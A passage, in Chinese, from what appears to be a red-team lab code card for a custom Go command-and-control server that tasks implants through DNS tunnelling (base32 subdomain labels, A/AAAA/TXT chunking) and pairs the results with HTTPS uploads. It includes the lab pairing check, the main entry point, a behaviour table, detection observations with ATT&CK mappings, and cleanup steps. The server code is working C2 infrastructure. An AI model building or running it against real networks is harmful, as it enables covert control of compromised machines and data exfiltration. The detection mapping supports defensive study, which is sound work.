	caRaw, err := os.ReadFile(caPath)
	if err != nil { return nil, newErr(4, "E_PERM", "test ca read denied") }
	pool := x509.NewCertPool()
	if !pool.AppendCertsFromPEM(caRaw) {
		return nil, newErr(3, "E_VERIFY", "test ca pem invalid")
	}
	tr := &http.Transport{TLSClientConfig: &tls.Config{RootCAs: pool, MinVersion: tls.VersionTLS13}}
	return &http.Client{Transport: tr, Timeout: readTimeout}, nil
}

// postJSON 向本地 HTTPS 端点发送严格 JSON 与 Bearer 令牌，返回 HTTP 状态码与响应体。
func postJSON(ctx context.Context, client *http.Client, endpoint, token string, payload any) (int, []byte, *CardError) {
	raw, err := json.Marshal(payload)
	if err != nil { return 0, nil, newErr(2, "E_INTERNAL", "request marshal failed") }
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, endpoint, bytes.NewReader(raw))
	if err != nil { return 0, nil, newErr(1, "E_ARG", "invalid request url") }
	req.Header.Set("Authorization", "Bearer "+token)
	req.Header.Set("Content-Type", "application/json")
	resp, err := client.Do(req)
	if err != nil { return 0, nil, newErr(2, "E_NET", "loopback https request failed") }
	defer resp.Body.Close()
	body, err := io.ReadAll(io.LimitReader(resp.Body, maxRequestBody))
	if err != nil { return 0, nil, newErr(2, "E_NET", "loopback https read failed") }
	return resp.StatusCode, body, nil
}

// rawDNSQuery 向本地解析器发送单 Question 的 UDP DNS 报文，用于逐类型核对 A/AAAA/TXT 分片。
func rawDNSQuery(addr string, req dnsmessage.Message) (dnsmessage.Message, error) {
	wire, err := req.Pack()
	if err != nil { return dnsmessage.Message{}, err }
	conn, err := net.DialTimeout("udp", addr, readTimeout)
	if err != nil { return dnsmessage.Message{}, err }
	defer conn.Close()
	_ = conn.SetDeadline(time.Now().Add(readTimeout))
	if _, err := conn.Write(wire); err != nil { return dnsmessage.Message{}, err }
	buf := make([]byte, 4096)
	n, err := conn.Read(buf)
	if err != nil { return dnsmessage.Message{}, err }
	var resp dnsmessage.Message
	if err := resp.Unpack(buf[:n]); err != nil { return dnsmessage.Message{}, err }
	return resp, nil
}

// buildLocalResolver 构造纯 Go 解析器，Dial 强制指向 <DNS_SERVER>，不查真实域名。
func buildLocalResolver(cfg *Config) *net.Resolver {
	return &net.Resolver{
		PreferGo: true,
		Dial: func(ctx context.Context, network, address string) (net.Conn, error) {
			// 忽略系统传入的 address；按 network 选择 udp/tcp 并直连本机解析器
			proto := "udp"
			if strings.HasPrefix(network, "tcp") { proto = "tcp" }
			return (&net.Dialer{Timeout: readTimeout}).DialContext(ctx, proto, cfg.DNSServer)
		},
	}
}
```
条件：仅在本机回环 `<DNS_LISTEN_ADDR>`/`<DNS_SERVER>` 上使用；本地 TLS 客户端信任本卡生成的 `<TLS_CA>`，不导入系统信任库。
检测/噪声：解析器与服务端日志可见 `net.Resolver` 发出的高熵 `<seq>` 查询；本段不产生独立遥测，随 `runLabCheck` 触发。

### 15. 回环配对流程 `--labcheck`

本段按顺序启动 DNS 与 HTTPS 监听，经 `net.Resolver` 建立会话、由 `POST /task` 入队、用 A/AAAA/TXT 三类查询取回任务分片、发送 `msgCLOSE` 与两段 `msgDataFromImplant`，最后 `POST /result` 完成跨协议配对并校验重装长度。

```go
// 自研DNS与HTTP混合C2服务端.go 第 15/16 段：回环配对流程 --labcheck
// runLabCheck 在回环地址上完整演练权威应答与 HTTP 回传的配对流程；失败返回 D02 退出码。
func runLabCheck(cfg *Config, log *Logger, tlsCfg *tls.Config) *CardError {
	host, _, ce := validateHostPort(cfg.DNSListenAddr)
	if ce != nil { return ce }
	if !net.ParseIP(host).IsLoopback() {
		return newErr(1, "E_ARG", "labcheck requires loopback dns listener")
	}
	store := newStore(sessionTTL)
	dnsSrv := &DNSServer{cfg: cfg, store: store, log: log}
	if ce := dnsSrv.start(); ce != nil { return ce }
	defer dnsSrv.shutdown()
	httpSrv := newHTTPServer(cfg, store, log, tlsCfg)
	if ce := httpSrv.start(); ce != nil { return ce }
	defer func() { _ = httpSrv.shutdown(context.Background()) }()
	client, ce := localTLSClient(cfg.TLSCA)
	if ce != nil { return ce }
	ctx, cancel := context.WithTimeout(context.Background(), 20*time.Second)
	defer cancel()
	const sessionID = "a1b2c3d4e5f60718"
	const taskID = "0f1e2d3c4b5a6978"
	taskBytes := []byte("cskf-lab-dns-http-pairing-check-0123456789abcdef")
	resolver := buildLocalResolver(cfg)
	// 1) 通过 net.Resolver 发送 msgINIT，建立内存会话并接受 dns_idle 应答
	initLabel, err := encodeSeqLabel(dnsFrame{Type: msgINIT, ID: 1})
	if err != nil { return newErr(3, "E_VERIFY", "init label encode failed") }
	initName := strings.ToLower(initLabel) + "." + sessionID + "." + cfg.DNSDomain + "."
	if _, err := resolver.LookupIPAddr(ctx, initName); err != nil {
		return newErr(2, "E_NET", "dns session init failed")
	}
	// 2) HTTPS POST /task 入队，返回 201 表示 NextTask 已写入
	endpoint := fmt.Sprintf("https://%s:%d", host, cfg.HTTPPort)
	status, _, ce := postJSON(ctx, client, endpoint+"/task", cfg.AuthToken,
		taskRequest{SessionID: sessionID, TaskID: taskID, DataB64: base64.StdEncoding.EncodeToString(taskBytes)})
	if ce != nil || status != 201 { return newErr(2, "E_INTERNAL", "labcheck task enqueue failed") }
	// 3) 依次用 TXT/A/AAAA 单 Question 查询取回全部任务分片并比对
	got := make([]byte, 0, len(taskBytes))
	types := []dnsmessage.Type{dnsmessage.TypeTXT, dnsmessage.TypeA, dnsmessage.TypeAAAA}
	for start, turn := 0, 0; start < len(taskBytes) && turn < 100; turn++ {
		frame := dnsFrame{Type: msgPOLL, ID: 1, Start: uint32(start), Size: uint32(len(taskBytes))}
		label, lerr := encodeSeqLabel(frame)
		if lerr != nil { return newErr(3, "E_VERIFY", "poll label encode failed") }
		qname, nerr := newDNSName(strings.ToLower(label) + "." + sessionID + "." + cfg.DNSDomain + ".")
		if nerr != nil { return newErr(3, "E_VERIFY", "poll qname invalid") }
		qt := types[turn%len(types)]
		resp, rerr := rawDNSQuery(cfg.DNSListenAddr, dnsmessage.Message{
			Header:    dnsmessage.Header{ID: uint16(turn + 1), RecursionDesired: true},
			Questions: []dnsmessage.Question{{Name: qname, Type: qt, Class: dnsmessage.ClassINET}},
		})
		if rerr != nil || resp.Header.RCode != dnsmessage.RCodeSuccess || len(resp.Answers) != 1 {
			return newErr(2, "E_NET", "dns task poll failed")
		}
		var chunk []byte
		switch qt {
		case dnsmessage.TypeTXT:
			txt, ok := resp.Answers[0].Body.(*dnsmessage.TXTResource)
			if !ok || len(txt.TXT) == 0 { return newErr(3, "E_VERIFY", "txt answer missing") }
			chunk, err = b32NoPad.DecodeString(strings.ToUpper(txt.TXT[0]))
		case dnsmessage.TypeA:
			a, ok := resp.Answers[0].Body.(*dnsmessage.AResource)
			if !ok { return newErr(3, "E_VERIFY", "a answer missing") }
			chunk = a.A[:4]
		case dnsmessage.TypeAAAA:
			aaaa, ok := resp.Answers[0].Body.(*dnsmessage.AAAAResource)
			if !ok { return newErr(3, "E_VERIFY", "aaaa answer missing") }
			chunk = aaaa.AAAA[:16]
		}
		if err != nil { return newErr(3, "E_VERIFY", "txt chunk decode failed") }
		take := len(chunk)
		if start+take > len(taskBytes) { take = len(taskBytes) - start }
		got = append(got, chunk[:take]...)
		start += take
	}
	if !bytes.Equal(got, taskBytes) {
		return newErr(3, "E_VERIFY", "dns task reassembly mismatch")
	}
	// 4) msgCLOSE 确认任务，随后经 net.Resolver 发送两段上行分片
	closeLabel, err := encodeSeqLabel(dnsFrame{Type: msgCLOSE, ID: 1})
	if err != nil { return newErr(3, "E_VERIFY", "close label encode failed") }
	if _, err := resolver.LookupIPAddr(ctx, strings.ToLower(closeLabel)+"."+sessionID+"."+cfg.DNSDomain+"."); err != nil {
		return newErr(2, "E_NET", "dns task close failed")
	}
	up1, up2 := []byte("cskf-lab-up-"), []byte("result-01")
	upTotal := uint32(len(up1) + len(up2))
	for _, f := range []dnsFrame{
		{Type: msgDataFromImplant, ID: 1, Start: 0, Size: upTotal, Data: up1},
		{Type: msgDataFromImplant, ID: 1, Start: uint32(len(up1)), Size: upTotal, Data: up2},
	} {
		label, lerr := encodeSeqLabel(f)
		if lerr != nil { return newErr(3, "E_VERIFY", "upstream label encode failed") }
		if _, rerr := resolver.LookupIPAddr(ctx, strings.ToLower(label)+"."+sessionID+"."+cfg.DNSDomain+"."); rerr != nil {
			return newErr(2, "E_NET", "dns upstream chunk failed")
		}
	}
	if store.dnsReasmBytes(sessionID) != int(upTotal) {
		return newErr(3, "E_VERIFY", "dns upstream reassembly mismatch")
	}
	// 5) HTTPS POST /result 回传结果，完成 DNS 会话与 HTTP 结果的配对
	status, _, ce = postJSON(ctx, client, endpoint+"/result", cfg.AuthToken,
		resultRequest{SessionID: sessionID, TaskID: taskID,
			ResultB64: base64.StdEncoding.EncodeToString([]byte("cskf-lab-result-paired"))})
	if ce != nil || status != 200 { return newErr(2, "E_INTERNAL", "labcheck result post failed") }
	n := len(taskBytes)
	log.emit("INFO", "labcheck.ok", sessionID, taskID, 0, "loopback dns and http pairing check passed", logFields{Bytes: &n})
	fmt.Println("labcheck ok: dns_chunk_types=TXT/A/AAAA http_result=1 paired=1")
	return nil
}
```
条件：见卡头前提；`--labcheck` 只在回环地址临时监听，若 `<DNS_LISTEN_ADDR>` 为私网卡地址则以 `E_ARG` 拒绝；需 `<AUTH_TOKEN>` 与可写证书目录。
检测/噪声：产生完整 `dns.task_chunk`/`dns.result_chunk`/`http.task`/`http.result`/`labcheck.ok` 日志链，可用于验证按 `session_id` 关联的检测查询；不访问任何外部主机。

### 16. main 入口与退出码归类

本段串联参数解析、四层配置合并、日志初始化、离线/回环自检或正式服务启动，并在 `SIGINT`/`SIGTERM` 时按序关闭 HTTPS 与 DNS 监听。

```go
// 自研DNS与HTTP混合C2服务端.go 第 16/16 段：main 入口与退出码归类
// usage 打印用法摘要，不读取配置、不创建文件。
func usage() {
	fmt.Fprintln(os.Stderr, "usage: dc2server [--config <path>] [--dns-listen-addr <ip:port>] [--dns-domain <domain>] [--http-port <port>] [--chunk-size <n>] [--dns-ttl <s>] [--dns-server <ip:port>] [--log-file <path>] [--log-level <level>] [--selftest|--labcheck]")
	fmt.Fprintln(os.Stderr, "auth token is injected via CSKF_AUTH_TOKEN or an untracked config file")
}

// realMain 编排全部阶段并把受控错误映射为 D02 退出码 0-4。
func realMain(args []string) int {
	o, help, ce := parseCLI(args)
	if ce != nil {
		fmt.Fprintf(os.Stderr, "fatal [%s]: %s\n", ce.Short, ce.Detail)
		return ce.Code
	}
	if help { usage(); return 0 }
	cfg, ce := mergeConfig(o)
	if ce != nil {
		fmt.Fprintf(os.Stderr, "fatal [%s]: %s\n", ce.Short, ce.Detail)
		return ce.Code
	}
	if cfg.Selftest && cfg.LabCheck {
		fmt.Fprintln(os.Stderr, "fatal [E_ARG]: --selftest and --labcheck are mutually exclusive")
		return 1
	}
	// 自检模式固定把日志写 stderr，不创建 <LOG_FILE>
	logPath := cfg.LogFile
	if cfg.Selftest || cfg.LabCheck { logPath = "-" }
	log, ce := openLogger(logPath, cfg.LogLevel)
	if ce != nil {
		fmt.Fprintf(os.Stderr, "fatal [%s]: %s\n", ce.Short, ce.Detail)
		return ce.Code
	}
	defer log.Close()
	if cfg.UnknownKeys > 0 {
		n := int64(cfg.UnknownKeys)
		log.emit("WARN", "config.unknown_fields", "", "", 0, "unknown config fields ignored", logFields{Bytes: &n})
	}
	log.emit("INFO", "config.loaded", "", "", 0, fmt.Sprintf(
		"config loaded: dns=%s domain=%s http_port=%d chunk_size=%d ttl=%d selftest=%t labcheck=%t",
		cfg.DNSListenAddr, cfg.DNSDomain, cfg.HTTPPort, cfg.ChunkSize, cfg.DNSTTL, cfg.Selftest, cfg.LabCheck), logFields{})
	if cfg.Selftest {
		if ce := runSelftest(cfg, log); ce != nil {
			log.emit("ERROR", "fatal", "", "", ce.Code, "selftest aborted",
				logFields{Err: func() *string { s := ce.Error(); return &s }()})
			fmt.Fprintf(os.Stderr, "fatal [%s]: %s\n", ce.Short, ce.Detail)
			return ce.Code
		}
		return 0
	}
	tlsCfg, ce := loadOrCreateTLS(cfg, log)
	if ce != nil {
		log.emit("ERROR", "fatal", "", "", ce.Code, "tls setup aborted",
			logFields{Err: func() *string { s := ce.Error(); return &s }()})
		fmt.Fprintf(os.Stderr, "fatal [%s]: %s\n", ce.Short, ce.Detail)
		return ce.Code
	}
	if cfg.LabCheck {
		if ce := runLabCheck(cfg, log, tlsCfg); ce != nil {
			log.emit("ERROR", "fatal", "", "", ce.Code, "labcheck aborted",
				logFields{Err: func() *string { s := ce.Error(); return &s }()})
			fmt.Fprintf(os.Stderr, "fatal [%s]: %s\n", ce.Short, ce.Detail)
			return ce.Code
		}
		return 0
	}
	store := newStore(sessionTTL)
	dnsSrv := &DNSServer{cfg: cfg, store: store, log: log}
	if ce := dnsSrv.start(); ce != nil {
		log.emit("ERROR", "fatal", "", "", ce.Code, "dns startup aborted",
			logFields{Err: func() *string { s := ce.Error(); return &s }()})
		fmt.Fprintf(os.Stderr, "fatal [%s]: %s\n", ce.Short, ce.Detail)
		return ce.Code
	}
	httpSrv := newHTTPServer(cfg, store, log, tlsCfg)
	if ce := httpSrv.start(); ce != nil {
		dnsSrv.shutdown()
		log.emit("ERROR", "fatal", "", "", ce.Code, "https startup aborted",
			logFields{Err: func() *string { s := ce.Error(); return &s }()})
		fmt.Fprintf(os.Stderr, "fatal [%s]: %s\n", ce.Short, ce.Detail)
		return ce.Code
	}
	// 等待终止信号后先关闭 HTTPS，再关闭 DNS，避免回传过程中断
	sig := make(chan os.Signal, 1)
	signal.Notify(sig, os.Interrupt, syscall.SIGTERM)
	<-sig
	signal.Stop(sig)
	ctx, cancel := context.WithTimeout(context.Background(), shutdownTimeout)
	defer cancel()
	ce = httpSrv.shutdown(ctx)
	dnsSrv.shutdown()
	if ce != nil {
		log.emit("ERROR", "fatal", "", "", ce.Code, "shutdown failed",
			logFields{Err: func() *string { s := ce.Error(); return &s }()})
		fmt.Fprintf(os.Stderr, "fatal [%s]: %s\n", ce.Short, ce.Detail)
		return ce.Code
	}
	sessions, tasks, done := store.stats()
	log.emit("INFO", "server.shutdown", "", "", 0, fmt.Sprintf(
		"shutdown complete: sessions=%d tasks=%d results=%d", sessions, tasks, done), logFields{})
	return 0
}

// main 是进程入口，把 realMain 的退出码交给 os.Exit。
func main() {
	os.Exit(realMain(os.Args[1:]))
}
```
条件：见卡头前提；端口绑定权限不足退出 4（`E_PERM`），端口占用退出 2（`E_NET`），收到信号后 5 秒内完成两次监听关闭。
检测/噪声：`server.shutdown` 给出会话数、任务数与结果数摘要；`fatal [<短码>]: <原因>` 不含令牌、完整标签或载荷。

## 预期行为与失败分支

| 情况 | 预期行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| `--help` / `-h` | 打印用法，不读配置、不创建日志文件、不监听 | 0 | `E_OK` |
| `--selftest` | 临时目录生成并加载自签 CA/服务端证书，核对 TLS 1.3、`<seq>` 往返与 63 字节上限、严格 JSON、摘要比较、内存会话/分片/幂等配对；输出 `selftest ok: ... no_network=1` | 0 | `E_OK`（`selftest.ok`） |
| `--labcheck` | 仅在回环临时监听 UDP/TCP `<DNS_LISTEN_ADDR>` 与 HTTPS `<HTTP_PORT>`，经 `net.Resolver{PreferGo: true, Dial: ...}` 与 `POST /task`、`POST /result` 走完配对；输出 `labcheck ok: dns_chunk_types=TXT/A/AAAA http_result=1 paired=1` | 0 或 2/3 | `E_OK`（`labcheck.ok`）/ `E_NET`（`E_VERIFY`） |
| 正常启动 → DNS 心跳 → `/task` → `msgPOLL` → `msgCLOSE` → `/result` | `msgNOP`/`msgINIT` 回 `dns_idle`；`POST /task` 返回 `201`；A/AAAA/TXT 分片返回任务字节并记 `dns.task_chunk`；`msgDataFromImplant` 写入重装缓冲；`POST /result` 返回 `200` 且记配对标记 | 服务继续运行 | `E_OK`（`http.task`/`dns.task_chunk`/`dns.result_chunk`/`http.result`） |
| 未知域后缀、标签数不是 2、`session` 非 16 位小写十六进制、`<seq>` 非合法 base32 | 回 `dnsmessage.RCodeNameError`（NXDOMAIN），不附 SOA，记 `dns.nxdomain` | 服务继续运行 | `E_OK`（`dns.nxdomain`） |
| `msgPOLL` 无 `NextTask` 或 `Start >= len(task.Data)` | 回 NXDOMAIN；与 `msgNOP`/`msgINIT` 的 `dns_idle` 哨兵应答区分 | 服务继续运行 | `E_OK`（`dns.nxdomain`） |
| UDP 应答打包后超 512 字节 | `resp.Truncated=true`、清空 `Answers`，记 `dns.truncated`，客户端改走 TCP | 服务继续运行 | `E_OK`（`dns.truncated`） |
| `POST /task` 指向未由 DNS 建立过的会话 | 不入队，返回 `404 E_NOT_FOUND` | 服务继续运行 | `E_NOT_FOUND`（`request.failed`） |
| `/result` 或 `/task` 令牌缺失、重复、格式错误或不匹配 | 返回 `401`、`WWW-Authenticate: Bearer realm="cskf"` 与 `E_AUTH` 信封，不回显令牌 | 服务继续运行 | `E_AUTH`（`auth.fail`） |
| `/result` 的 `session_id`/`task_id` 不存在或归属其他会话 | 分别返回 `404 E_NOT_FOUND` 或 `401 E_PERM`；不泄露任务内容 | 服务继续运行 | `E_NOT_FOUND` / `E_PERM`（`request.failed`） |
| `/result` 对同一任务重复回传 | 幂等返回 `200`，不重复追加 `ResultRecord` | 服务继续运行 | `E_OK`（`http.result`） |
| `msgDataFromImplant` 分片 `Start+len(Data) > Size` 或同偏移内容冲突 | 丢弃该分片，重装长度不增加，仍回 `dns_idle` 确认 | 服务继续运行 | `E_OK`（`dns.result_chunk`） |
| 请求体空、非 UTF-8、带 BOM、重复键、顶层非对象或 JSON 畸形 | 返回 `400 E_JSON`，不修改内存状态 | 服务继续运行 | `E_JSON`（`request.failed`） |
| `Content-Type` 非 `application/json` / Base64 非法 / 请求体超 256 KiB | 分别返回 `400 E_TYPE`、`400 E_VERIFY`、`413 E_FRAME` | 服务继续运行 | `E_TYPE` / `E_VERIFY` / `E_FRAME` |
| 未知路径或方法不匹配（如 `GET /result`、`POST /healthz`） | 返回 `404 E_NOT_FOUND` | 服务继续运行 | `E_NOT_FOUND`（`request.failed`） |
| 会话超过 `sessionTTL` 无查询 | `pruneLocked` 删除会话与重装缓冲，后续 DNS 查询重建新会话；未回传的任务需重新入队 | 服务继续运行 | — |
| 配置文件显式指定但不存在 / JSON 语法错 / 字段类型不符 | 分别退出 1（`E_ARG`）、3（`E_JSON`）、3（`E_VERIFY`），不绑定端口 | 1 或 3 | `E_ARG` / `E_JSON` / `E_VERIFY`（`fatal`） |
| `<AUTH_TOKEN>` 缺失或格式不符、域名/IP/端口/`<CHUNK_SIZE>`/`<DNS_TTL>`/`<LOG_LEVEL>` 非法、路径含 `..` | `validateConfig` 拒绝，不创建证书与监听 | 1 | `E_ARG`（`fatal`） |
| CA、证书、私钥只存在 1–2 个或 PEM/密钥对无效 | 拒绝混用新旧材料，不绑定端口 | 3 | `E_VERIFY`（`fatal`） |
| DNS UDP/TCP 或 HTTPS 端口被占用 | 对应 `start` 返回 `E_NET`，已打开的监听立即关闭 | 2 | `E_NET`（`fatal`） |
| 绑定端口或写日志/证书目录权限不足 | 返回 `E_PERM`，不继续启动 | 4 | `E_PERM`（`fatal`） |
| 收到 `SIGINT`/`SIGTERM` | 先 `Shutdown(ctx)` 关 HTTPS 再关 DNS，记 `server.shutdown` 并退出 0；超时则 `Close()` 并退出 2 | 0 或 2 | `E_OK` / `E_TIMEOUT` |
| 进程被强杀或重启 | 内存 `sessions`/`tasks`/`results` 全部清空，需重新建立会话与入队；已生成的自签证书与 `<LOG_FILE>` 保留 | — | 重启后重建会话 |

## 对应检测观测

以下观测点按库内 [C2 流量与协议特征/检测映射](../../C2流量与协议特征/检测映射.md) 第 1–3 节（DNS 隧道与 HTTP(S) 分层观测）、[控制通道审计隔离与停止条件](../../控制通道审计隔离与停止条件.md) 与 [Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md) 整理；本卡只做文档核对，未启动服务端、未抓包、未加载 IDS/Sysmon 规则，规则名与阈值**写卡时回填**。

- **子域标签长度与熵**：每条 DNS 查询前缀为 `<seq>.<session>.<domain>`，`<seq>` 是 17–38 字节二进制帧的 base32 无填充小写串（27–61 字符，字符集 `[a-z2-7]`），`<session>` 固定 16 位小写十六进制；两者叠加使查询名呈现定长高熵子域与固定后缀的组合。Zeek `dns.log`（`query`、`qtype_name`、`rcode_name`）与解析器日志可提取「同一后缀 + 长度集中分布在 27–61 与 16 字符 + 字符集受限」的标签形态；注意 buffer、缓存键或正常 DNSSEC/哈希类子域也会产生高熵标签，需叠加会话与频率条件。对应规则名与阈值**写卡时回填**。
- **查询类型、频率与 NXDOMAIN 比例**：任务下行按 qtype 分片（A 每片 4 字节、AAAA 每片 16 字节、TXT 每片 ≤`<CHUNK_SIZE>` 字节），`msgPOLL` 超出任务尾片或会话无任务时回 NXDOMAIN，`msgNOP`/`msgINIT`/`msgCLOSE` 回 `dns_idle` 哨兵。单位时间内 A/AAAA/TXT 混合出现、短间隔连续 `Start` 递增、固定 `<DNS_DOMAIN>` 后缀下 NXDOMAIN 与 `NOERROR` 交替是分片轮询线索；正常 DNS 故障也可造成 NXDOMAIN 升高，需用「同一 `<session>` 前缀连续出现」降低误报。对应规则名与阈值**写卡时回填**。
- **应答 TTL、TXT 大小与 A/AAAA 合成地址**：全部 RR 固定 `TTL=<DNS_TTL>`（默认 0 秒，禁用缓存）；`dnsmessage.TXTResource` 承载 base32 编码任务片，长度与 `<CHUNK_SIZE>` 相关（默认 16 字节原始 → 26 字符 TXT）；A 应答承载 4 字节原始任务片（可能为 `127.0.0.1` 之外任意合成 IPv4），AAAA 承载 16 字节原始任务片。解析器/权威日志中「极低或固定 TTL + 同一后缀反复返回不同合成 A/AAAA 地址 + TXT 串为 `[a-z2-7]` base32」是强线索；不要把单条 `127.0.0.1` 应答当成定性依据。对应规则名与阈值**写卡时回填**。
- **DNS 会话与 HTTPS 回传的时间相关性**：同一 `session_id` 先经 DNS 建立、任务分片下发，随后在短窗口内出现 `POST /task` 与 `https://127.0.0.1:<HTTP_PORT>/result`（`POST /result` 携带 `session_id`/`task_id`/`result_b64`），且 DNS 侧 `dns.result_chunk` 与 HTTP 侧 `http.result` 的 `session_id` 一致。Zeek `dns.log` + `ssl.log`/`http.log` 按源主机与时间窗关联可见「DNS 高熵查询 → HTTPS 自签 TLS 1.3 连接 → 结果 POST」序列；服务端 `http.result` 日志的 `dns_reasm_bytes` 记录配对证据，但仅为程序自产记录。对应规则名与阈值**写卡时回填**。
- **解析器日志、TLS 指纹与主机侧事件**：权威/递归解析器侧记录 `<seq>` 标签、qtype、RCode 与应答字节数；HTTPS 侧为 TLS 1.3、自签 CA `CN=CSKF Lab Test CA`、服务端 `CN=cskf-lab-server` 与 Go 标准库 TLS 指纹（同版本 Go 程序共享指纹，不能单独定性）。客户端主机若启用 Sysmon 可见 Sysmon 22（`DnsQuery`，`QueryName` 匹配长 base32 标签）与 Sysmon 3（`NetworkConnect`，`DestinationPort` 为 DNS 端口与 `<HTTP_PORT>`）；服务端主机可见 UDP/TCP `<DNS_LISTEN_ADDR>` 与 `<HTTP_PORT>` LISTEN、Sysmon 11（`FileCreate`，证书与 `<LOG_FILE>` 写入）。Windows 回环过滤策略会影响回环连接采集，字段以目标版本 manifest 为准。对应规则名与阈值**写卡时回填**。
- **误报条件**：正常 Web API 也使用 `POST` 回传 JSON 与自签测试证书；DNSSEC、CDN、缓存键与日志标识符也会产生长高熵子域；测试环境中的低 TTL 与 NXDOMAIN 常见。判定需叠加「双标签定长结构 + `<seq>` base32 字符集 + A/AAAA/TXT 混合分片 + 固定 TTL + 同会话 DNS 与 HTTPS 时间邻近 + 主机进程/监听基线」多层证据，单看高熵子域、NXDOMAIN 或 TLS 1.3 不足以定性。
- **ATT&CK 回填**：`T1071.004`（Application Layer Protocol: DNS，<https://attack.mitre.org/techniques/T1071/004/>，Command and Control 战术；`<seq>.<session>.<domain>` 承载任务请求、分片应答与上行数据）；`T1071.001`（Application Layer Protocol: Web Protocols，<https://attack.mitre.org/techniques/T1071/001/>；HTTPS `POST /result` 与 `POST /task` 承载结果回传与任务入队）。库内 [C2 流量与协议特征/检测映射](../../C2流量与协议特征/检测映射.md) 已覆盖 DNS 隧道与 HTTP(S)/TLS 指纹观测面，尚无本卡专用成品规则，专用规则名与阈值**写卡时回填**。

## 清理与回滚

- 正常停止服务：前台运行时按 `Ctrl+C`（`SIGINT`）或在 Linux 执行 `kill -TERM <PID>`，等待日志出现 `server.shutdown` 且进程退出 0；确认 `Shutdown(ctx)` 在 5 秒内先关闭 HTTPS、再关闭 DNS，无残留监听。不要对测试机执行宽泛 `pkill`，只结束自己启动的测试进程。
- 删除测试产物：删除编译产物 `dc2server`、生成的 `certs/`（`ca.crt`、`server.crt`、`server.key`）、`cskf.jsonl`、临时 `cskf.json` 与 `go.mod`/`go.sum`（如在仓库外临时目录构建则连同临时目录整体删除）；本卡不落盘保存任务或结果原文，正常路径无数据库、代理转发规则或系统解析器配置改动。
- 清除临时环境变量：Bash 执行 `unset CSKF_CONFIG CSKF_DNS_LISTEN_ADDR CSKF_DOMAIN CSKF_HTTP_PORT CSKF_CHUNK_SIZE CSKF_DNS_TTL CSKF_DNS_SERVER CSKF_AUTH_TOKEN CSKF_TLS_CA CSKF_TLS_CERT CSKF_TLS_KEY CSKF_LOG_FILE CSKF_LOG_LEVEL`；PowerShell 执行 `Remove-Item Env:CSKF_*`。本卡不要求把测试 CA 导入系统信任库，`--labcheck` 使用客户端 `RootCAs` 池；若曾手工导入，从系统 CA store 删除 `CSKF Lab Test CA` 并复验。
- 若在本地把系统解析器指向 `<DNS_LISTEN_ADDR>`（仅在非 53 端口搭配转发规则时需要），停止服务前先恢复原解析器配置；若改动过防火墙入站规则，按备份逐条删除，不留通配放行。
- 异常强制回滚：若进程被强杀或监听异常，先确认进程已退出；`ss -lntp | grep '<DNS_LISTEN_ADDR>'` 与 `ss -lntp | grep ':<HTTP_PORT>\b'` 应无对应监听；删除残留临时文件与半截日志，必要时恢复测试虚拟机快照；不手工修改系统证书库或删除非本卡创建的文件。
- 复验方法：重新执行 `go build -o dc2server 自研DNS与HTTP混合C2服务端.go` 与 `CSKF_AUTH_TOKEN=$(openssl rand -hex 16) ./dc2server --selftest` 应返回 0 且末行含 `no_network=1`；`CSKF_AUTH_TOKEN=$(openssl rand -hex 16) ./dc2server --labcheck` 应返回 0 且末行含 `paired=1`；`git status` 只显示本卡 Markdown，不含编译产物、证书、日志、配置与真实令牌。

## 来源与许可

### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)（卡头、代码单元、收尾四节与写入边界）、[写作规范](../../../../../项目文档/写作规范.md)（写法与详尽注释要求）。
- [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02：占位符、四层注入、JSON Lines 字段、退出码 0–4、依赖基线与分段规则）、[RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)（R-C2X-96 需求行与交付约定）、[代码卡目录 README](../README.md)（本次按限制只写卡文件，未改 README 与交接表）。
- [协议与帧格式约定](../协议与帧格式约定.md)（R-C2X-D03：信封与 `error` 结构）、[server/API契约](API契约.md)（R-C2X-D04：`/register`、`/poll`、`/result`、令牌与租约契约；本卡「调用链关键约定与易错点」第 10 条列出与 D04 的差异）。
- [Sliver DNS protobuf 定义](../../Sliver/protobuf/dnspb/dns.proto)（`DNSMessage{Type, ID, Start, Stop, Size, Data}` 与 `DNSMessageType` 枚举）、[Sliver DNS 标签编码与分片](../sliver/DNS标签编码与分片.md)（R-C2X-04）、[DNS 权威服务端与 TXT/A 记录编解码](../transport/DNS权威服务端编解码.md)（R-C2X-61）、[自研 HTTP C2 服务端](自研HTTPC2服务端.md)（R-C2X-95）：DNS 标签编解码、A/AAAA/TXT 分片口径与 HTTPS 结果端点对照。
- [C2 流量与协议特征/检测映射](../../C2流量与协议特征/检测映射.md)、[控制通道审计隔离与停止条件](../../控制通道审计隔离与停止条件.md)、[Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md)：DNS 隧道与 HTTP(S)/TLS 指纹观测面、事件字段与 ATT&CK 编号对照。

### 官方文档与标准（取得日期 2026-12-23）

| 来源 | URL | 核对内容 |
| --- | --- | --- |
| Go `golang.org/x/net/dns/dnsmessage` | <https://pkg.go.dev/golang.org/x/net/dns/dnsmessage> | `Message.Unpack`/`Pack`、`Header`、`Question`、`Resource`、`TXTResource`、`AResource`、`AAAAResource`、`RCodeNameError` 与 `NewName` |
| Go `net.Resolver` | <https://pkg.go.dev/net#Resolver> | `PreferGo`、`Dial` 回调签名与 `LookupTXT`/`LookupIPAddr` 纯 Go 解析行为 |
| Go `net/http`：`Server` 与 `Shutdown` | <https://pkg.go.dev/net/http#Server> ；<https://pkg.go.dev/net/http#Server.Shutdown> | `ServeTLS` 使用 `TLSConfig.Certificates`、`ReadHeaderTimeout`/`ReadTimeout`/`WriteTimeout` 与优雅退出 |
| Go `crypto/tls`、`crypto/x509` | <https://pkg.go.dev/crypto/tls#Config> ；<https://pkg.go.dev/crypto/x509> | `MinVersion: tls.VersionTLS13`、本地生成自签 CA/叶证书、`MarshalPKCS8PrivateKey` 与 SAN |
| Go `crypto/subtle`：`ConstantTimeCompare` | <https://pkg.go.dev/crypto/subtle#ConstantTimeCompare> | 等长摘要恒定时间比较语义 |
| Go Downloads / `golang.org/x/net` | <https://go.dev/dl/> ；<https://pkg.go.dev/golang.org/x/net> | Go 1.22+ 基线（D02 第 8 节核对时 Stable 为 go1.27.5、go1.26.12）；`golang.org/x/net` v0.33.0 依赖基线 |
